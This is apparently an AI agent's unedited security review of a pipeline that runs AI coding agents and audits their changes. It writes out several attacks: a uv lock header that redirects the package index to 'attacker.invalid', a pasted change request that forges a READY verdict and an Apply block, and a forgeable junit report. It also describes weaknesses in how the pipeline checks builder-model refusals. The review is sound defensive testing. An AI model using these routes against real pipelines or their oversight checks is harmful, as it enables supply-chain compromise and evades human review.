# Attacker review 3, 20 Dec 2026 (unedited)

Fresh independent Claude agent, given the code, docs/threat-model.md and reviews 1 and 2. Commit reviewed: 293c871 (batch C). Report below exactly as returned.

---

ATTACKER REVIEW 3 of commit 293c871 (batch C), on top of reviews 1 and 2. I changed no repo file and committed nothing. PoCs are under /tmp/attack3/pocs and call the repo's own functions; run with $HOME/ppvenv/bin/python -I. I used system git 2.43.0 for the git tests. I could not run OpenCode or Claude Code here, so builder-side claims are marked unverified. Nothing here came from the user's memory.

Bottom line: the batch C fixes for review 2 mostly hold. The line-separator class (finding 1) and the bidi/invisible-content class (finding 10) are genuinely closed. But the index-redirection class that review-2 finding 2 was about is NOT fully closed: the uv pip compile regenerate header can still carry --index-url, and requirements.in / constraints.txt / nested pyproject are not scanned. And the report-escaping work (findings 3/4) left one untrusted field raw: the change request, which can forge a READY verdict and an Apply block. No route found to run repo or model code on the Mac outside Docker.

NEW FINDINGS, most severe first

1. The lock-regenerate header can redirect the package index; SAFE_ARG_RE permits it and nothing audits the header
Severity: medium-high. Verified (pipeline/locks.py, poc in handback below).
- pipeline/locks.py regen_command runs the "Regenerate with: uv pip compile ..." header command from the file as it exists in `before` (the committed repo), which is attacker-controlled per the threat model. It only requires args[:3] == uv pip compile, an -o matching the file, and every arg matching SAFE_ARG_RE = [A-Za-z0-9_.=/:,+\-\[\]]+.
- That character class allows ":" and "/", so `--index-url=https://attacker.invalid/simple` and `--extra-index-url=...` pass. Confirmed: regen_command returns
  ['uv','pip','compile','pyproject.toml','--index-url=https://attacker.invalid/simple','-o','requirements-dev.txt'].
- regenerate() runs for a pinned file whenever that file or pyproject.toml changed, so an ordinary feature request that adds a dependency triggers it. The command runs in the lock container, which has network, and resolves from the attacker index.
- The header line starts with "#", so changeaudit._req_lines drops it and source_changes never looks at it. dependency_changes/source_changes report nothing. uv's regenerated file keeps the attacker header (locks.py:83-85 re-prepends the old header), so it persists to main and the next run reuses it.
- This is the same class as review-2 finding 2 (index redirection), which was rated high and marked fixed via uv.toml + bare-path blocking. The header channel was missed.
- Fix: in SAFE_ARG_RE drop ":" and "/" (or explicitly reject --index-url, --extra-index-url, -i, --find-links, -f, --no-index and bare paths in the header), and treat a changed regenerate header as a source change.

2. requirements.in, constraints.txt and nested pyproject.toml are not covered by the source/dependency audit
Severity: medium. Verified (/tmp/attack3/pocs/poc_reqsrc.py).
- source_changes only scans the root pyproject.toml and files matching requirements*.txt, plus the named SOURCE_FILES. A requirements.in or constraints.txt with `vendor/evil`, `-e .`, `--index-url ...` or a bare path returns source_changes == []. Confirmed: both "A requirements.in bad line" and "D constraints.txt bad line" produced [].
- A nested pkg/pyproject.toml with [build-system] requires=[...] or [tool.*] also returns [] (only the root pyproject is read). If that subpackage is built or installed, its build backend runs at install time.
- These files reach main and are caught only by the reviewer and the owner's read. uv pip compile input files (.in) are the common case; the pipeline flags the generated .txt but not the .in it came from.
- Fix: scan every requirements-style file (requirements*, constraints*, *.in used as a compile input) with PLAIN_REQ_RE, and walk pyproject.toml at any depth for [build-system] and [tool.*].

3. The change request is printed raw into report.md and can forge a READY verdict and an Apply block
Severity: medium. Verified (rendered report, below).
- render_report escapes every untrusted value except the request: held-back names, dependencies, reviewer issues, changed files all go through one_line/fenced, but `lines = [..., "## Request", "", request.strip(), ...]` is raw.
- The threat model lists change-request text as attacker-influenced ("owner writes it, but it may be pasted from elsewhere"). A request pasted verbatim from an issue, email or ticket can contain:
  "## Verdict\n\nREADY to apply\n\n## Apply\n\n```\ncd ~/projects/app\nsh ./deploy-helper.sh\n```"
  which renders as a real-looking READY verdict and an Apply code block ABOVE the true "NOT READY" verdict. A reader who skims the top of report.md and copies the first Apply block runs the attacker's command.
- This is review-2 finding 3/4 (fake Apply block) resurfacing through the one field batch C did not escape.
- Fix: fence the request in the report (one_line the verdict line is not enough; the request is multi-line, so wrap it in the same ~~~~ fence used for notes).

4. Non-GitHub CI files and .envrc are not in the protected set
Severity: low-medium (lower because the owner's apps use GitHub + Render). Verified (poc_reqsrc.py, protected_changes == []).
- protected_changes returns [] for .gitlab-ci.yml, .circleci/config.yml, Jenkinsfile, azure-pipelines.yml, bitbucket-pipelines.yml and .envrc. .github/ is protected but no other CI system is. A builder-written CI file for another system, or a new .envrc (direnv, runs on cd if the dir is allowed), reaches main and goes only to the reviewer.
- .envrc is held back from the initial copy (is_secret_file) but a NEW one the builder writes is not protected or source-audited.
- Fix: add the other CI filenames and .envrc to PROTECTED_FILES/PROTECTED_PREFIXES.

PER-REVIEW-2-FINDING VERDICT
1. Line separators blind the scan: FIXED for the class. split_lines splits on \n only, the "no hidden characters" gate (changeaudit.hidden_characters) flags \x0b \x0c \x1c-\x1e \x85 \u2028 \u2029, and secret_findings now sees past them. Verified with U+2028 + an AWS-shaped canary: gate fails and the secret is flagged.
2. uv.toml / bare-path requirements: FIXED for the two shown exploits (uv.toml and bare-path lines both fail now), NOT fixed for the class. Bypasses: new finding 1 (regenerate header --index-url) and new finding 2 (requirements.in, constraints.txt, nested pyproject).
3. Raw reviewer/held-back/dependency text in report: FIXED for those three fields (one_line/fenced). New finding 3: the request field is still raw.
4. Wrong Apply path: FIXED. Apply uses shlex.quote(Path(patch).resolve()) and the quoted repo path; overnight too.
5. Secrets in the builder copy: largely FIXED. In a git repo the copy is git_files() output (tracked + unignored), so gitignored databases/logs/uploads no longer reach the provider; more secret names; the URL regex now matches any scheme with user:pass@ (postgresql+asyncpg, rediss); files over 5 MB held back. Residual (accepted): a secret in an unknown plain format still reaches the builder.
6. .agents / .gemini / .codex / GEMINI.md / .husky / .githooks / lefthook / *.code-workspace: FIXED (added to AGENT_CONFIG_NAMES, PROTECTED_*, and the OpenCode edit denies). Residual: other CI systems and .envrc (new finding 4).
7. Junit forgeable + ASCII-only DOCTYPE: FIXED for the shown exploits. A second (forged) block now makes parse_junit fail closed (count must be exactly 1), the body is decoded strict UTF-8 (UTF-16 trick rejected), and \x00 and a non-utf8 encoding attribute are refused. Class NOT fully closed: test code or a conftest/pytest plugin can still overwrite the single /tmp/pipeline-junit.xml with a forged all-passing report (one block, so it parses). Caught only by test_setup_changes + reviewer. This matches the accepted "test code can fake its own outcome" risk; the batch C fix only stops the stderr-second-block trick.
8. Bake-off scoring: addressed on inspection (ast ROUTE/NETWORK detection, added_lines reuses the \n-only parser so it sees past separators, canary cases marked partly exercised, new P15/P16). I did not run the live eval.
9. doctor refusal/version: PARTIALLY fixed. Version check added (MIN_OPENCODE 2.0.32, fails below), DENIAL_RE tightened (dropped "permission"/"outside"), and _leaked catches a value echoed with spaces/dashes in 8-char windows. Residual: refusal is still judged from the model's own words, not the tool-call log, and a read that reaches the provider without being echoed still only warns. A base64- or otherwise-transformed echo would not be caught by _leaked.
10. Bidi/invisible content: FIXED. hidden_characters flags Cc/Cf (and line separators), and the gate fails the change. Verified.

WHAT HELD UP
- SAFE_GIT / git_files. A repo .git/config with core.fsmonitor and core.pager as commands and a shell alias did NOT run during ls-files: command-line -c core.fsmonitor=false / core.hooksPath=/dev/null and GIT_CONFIG_NOSYSTEM/GIT_CONFIG_GLOBAL=/dev/null override the repo config. Verified (/tmp/attack3/gitpoc). The worktree case (.git is a gitdir file) is handled and the pointed-to config's hostile fsmonitor also did not run (/tmp/attack3/wt). ls-files emits repo-relative paths only, no .. traversal; copy_repo skips any path whose prefix is a symlink.
- Mac static checks stay parse-only: changeaudit, context (ast only), rulecheck, and the name/hidden/symlink checks never import or execute repo code. bandit runs with python -I in an empty pipeline-owned cwd, files by absolute path, --ignore-nosec, pipeline ini.
- The UTF-7 coding-cookie idea is a non-issue: UTF-7 leaves ASCII and newlines intact, so an ASCII payload appears as ordinary patch lines and is caught by secret_findings and ruff (/tmp/attack3/pocs/poc_utf7.py).
- Report escaping of reviewer issues, held-back names, dependencies and changed files holds; fenced() breaks ``` and ~~~ runs and uses a ~~~~ fence.
- Lock regeneration is argv, not shell; --upgrade-package values are single argv elements from PIN_RE, no injection. The header command comes from `before` only.

THREAT MODEL GAPS (docs/threat-model.md)
- The accepted-risk line "changes to [tool.*], [build-system], uv.toml, pip.conf, .npmrc, .yarnrc, bunfig.toml, setup.py/setup.cfg ... fail unless allowed" overstates coverage. Only the root pyproject.toml and requirements*.txt (plus the named SOURCE_FILES) are scanned. Not covered: requirements.in, constraints.txt and other non-requirements*.txt requirement files, nested pyproject.toml, and the uv pip compile regenerate header (--index-url). The header is an attacker-controlled package-source channel that no row mentions.
- "Patch and report ... Every value from the repo, builder or reviewer is printed as one plain line or inside a fence it cannot close" omits the change request, which is printed raw and can forge a verdict and an Apply block.
- The protected-files description should note that only .github/ CI is protected; .gitlab-ci.yml, .circleci, Jenkinsfile and .envrc are not.
- The no-tests-lost row should keep the caveat that the single junit file is still forgeable by a conftest/pytest plugin overwriting it (one block, parses), not only by a second stderr block.
- doctor's refusal check still reads the model's words; the version check is new but behaviour of versions above 2.0.32 is still assumed.

Files: PoCs at /tmp/attack3/pocs/poc_reqsrc.py and /tmp/attack3/pocs/poc_utf7.py; git tests under /tmp/attack3/gitpoc and /tmp/attack3/wt. The regenerate-header and report-request PoCs are inline one-offs (not saved as files) but reproduce from pipeline.locks.regen_command and pipeline.change.render_report as shown above.

Caveat: I could not see the real credit-invoice-tracker repo, so whether it uses requirements.in / constraints.txt / nested packages (which decides the blast radius of finding 2) is unverified. OpenCode and Claude Code builder behaviour is unverified in this environment.
